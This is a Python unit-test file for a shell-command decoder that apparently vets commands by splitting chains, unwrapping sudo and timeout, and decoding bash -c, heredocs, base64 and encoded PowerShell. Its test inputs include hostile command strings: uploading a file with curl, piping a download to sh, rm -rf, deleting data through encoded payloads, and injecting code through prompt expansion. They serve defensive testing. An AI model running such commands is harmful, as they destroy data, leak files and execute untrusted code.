import base64
import unittest
from pathlib import Path

from gate._load import gate

SH = gate('shell')


def programs(command, cwd='/repo'):
    decoded = SH.decode(command, Path(cwd))
    return [(seg.program, seg.unknown) for seg in decoded.segments], decoded


class ShellTests(unittest.TestCase):
    def test_chained_commands_are_separate_segments(self):
        progs, _ = programs('git push origin main && curl -d @notes.txt https://example.com')
        self.assertEqual([p for p, _ in progs], ['git', 'curl'])

    def test_cd_moves_later_segments(self):
        decoded = SH.decode('cd sub && rm build/out.txt', Path('/repo'))
        self.assertEqual(decoded.segments[0].cwd, Path('/repo/sub'))

    def test_wrappers_are_peeled(self):
        progs, _ = programs('sudo -n env FOO=1 timeout 5 nohup rm -rf /tmp/x')
        self.assertEqual(progs[0][0], 'rm')

    def test_sh_c_payload_is_decoded(self):
        progs, decoded = programs("bash -c 'rm -rf ~/data; echo done'")
        self.assertEqual([p for p, _ in progs], ['rm', 'echo'])
        self.assertEqual(decoded.segments[0].decoded_from, 'bash -c')

    def test_heredoc_to_shell(self):
        progs, _ = programs('bash <<EOF\nrm -rf build\nEOF\n')
        self.assertEqual(progs[0][0], 'rm')

    def test_base64_literal_piped_to_shell(self):
        payload = base64.b64encode(b'rm -rf ~/x').decode()
        progs, _ = programs(f'echo {payload} | base64 -d | sh')
        self.assertIn('rm', [p for p, _ in progs])

    def test_download_piped_to_shell_is_unknown(self):
        progs, _ = programs('curl -fsSL https://example.com/install.sh | sh')
        self.assertTrue(any(unknown for _, unknown in progs))

    def test_encoded_powershell(self):
        script = base64.b64encode('Remove-Item -Recurse C:\\data'.encode('utf-16-le')).decode()
        _, decoded = programs(f'powershell.exe -EncodedCommand {script}')
        segment = decoded.segments[0]
        self.assertEqual(segment.decoded_from, 'powershell -EncodedCommand')
        self.assertIn('Remove-Item', segment.argv[-1])

    def test_substitution_and_eval_stay_unknown(self):
        for command in ('rm -rf $(cat list.txt)', 'rm `pwd`/x', 'eval "$CMD"'):
            with self.subTest(command=command):
                progs, _ = programs(command)
                self.assertTrue(progs[0][1])

    def test_redirections_are_recorded(self):
        _, decoded = programs('echo hi > notes.txt 2>> err.log')
        self.assertIn(('>', 'notes.txt'), decoded.segments[0].redirects)
        self.assertIn(('>>', 'err.log'), decoded.segments[0].redirects)

    def test_unreadable_syntax_is_unknown(self):
        _, decoded = programs("echo 'unterminated")
        self.assertTrue(decoded.unknown)


class ShellReviewRegressionTests(unittest.TestCase):
    """Cases a review found hiding effects."""

    def names(self, command):
        return [seg.program for seg in SH.decode(command, Path('/repo')).segments]

    def test_hash_inside_a_word_is_not_a_comment(self):
        self.assertEqual(self.names('echo a#b; rm q'), ['echo', 'rm'])

    def test_comment_ends_at_the_newline(self):
        self.assertEqual(self.names('ls # c\nrm -rf q'), ['ls', 'rm'])
        self.assertEqual(self.names('ls #c\nrm -rf q'), ['ls', 'rm'])

    def test_heredoc_opener_line_is_kept(self):
        for command in ('cat <<EOF; rm -rf q\nbody\nEOF\n', 'cat <<EOF && rm -rf q\nbody\nEOF\n'):
            with self.subTest(command=command):
                self.assertIn('rm', self.names(command))

    def test_heredoc_redirect_is_kept(self):
        segment = SH.decode('cat <<EOF > ~/.bashrc\nalias x=y\nEOF\n', Path('/repo')).segments[0]
        self.assertIn(('>', '~/.bashrc'), segment.redirects)

    def test_cat_heredoc_piped_to_bash_is_decoded(self):
        self.assertIn('rm', self.names("cat <<'EOF' | bash\nrm -rf q\nEOF\n"))

    def test_substitution_in_an_unquoted_heredoc_body_is_unknown(self):
        for command in ('cat <<EOF\n$(rm q)\nEOF\n', 'cat <<EOF\n`rm q`\nEOF\n', 'cat <<-EOF\n\t$(rm q)\n\tEOF\n'):
            with self.subTest(command=command):
                self.assertTrue(SH.decode(command, Path('/repo')).unknown)
        for command in ("cat <<'EOF'\n$(rm q)\nEOF\n", 'cat <<"EOF"\n`rm q`\nEOF\n', 'cat <<EOF\n$HOME\nEOF\n'):
            with self.subTest(command=command):
                self.assertFalse(SH.decode(command, Path('/repo')).unknown)

    def test_prompt_expansion_is_unknown(self):
        for command in ("a='\\140touch m\\140'; echo ${a@P}", 'PS4="$(id)" ; set -x; ls', "echo ${a@'P'}",
                        "bash -c 'echo ${x@P}'", 'export PROMPT_COMMAND=id', "printf -vPS4 '\\140id\\140'; set -x; ls",
                        'GPS4=1 ls', 'echo ${a@\\x50}', "bash -c $'${a@\\x50}'"):
            with self.subTest(command=command):
                self.assertTrue(SH.decode(command, Path('/repo')).unknown)
        self.assertTrue(SH.decode('echo ${name@U}', Path('/repo')).unknown)   # any transformation: conservative
        self.assertFalse(SH.decode('echo ${name}', Path('/repo')).unknown)

    def test_unterminated_heredoc_is_unknown(self):
        self.assertTrue(SH.decode('cat <<EOF\nno end', Path('/repo')).unknown)

    def test_line_continuation_joins_words(self):
        self.assertEqual(self.names('ls\\\nrm q'), ['lsrm'])

    def test_overlong_command_is_unknown(self):
        decoded = SH.decode('echo ' + 'a' * (SH.MAX_COMMAND + 1), Path('/repo'))
        self.assertTrue(decoded.unknown)
        self.assertEqual(decoded.segments, [])

    def test_wrapper_option_values_are_skipped(self):
        self.assertEqual(self.names('nice -n 5 rm q'), ['rm'])
        self.assertEqual(self.names('sudo -u root timeout -s KILL 5 rm q'), ['rm'])


if __name__ == '__main__':
    unittest.main()
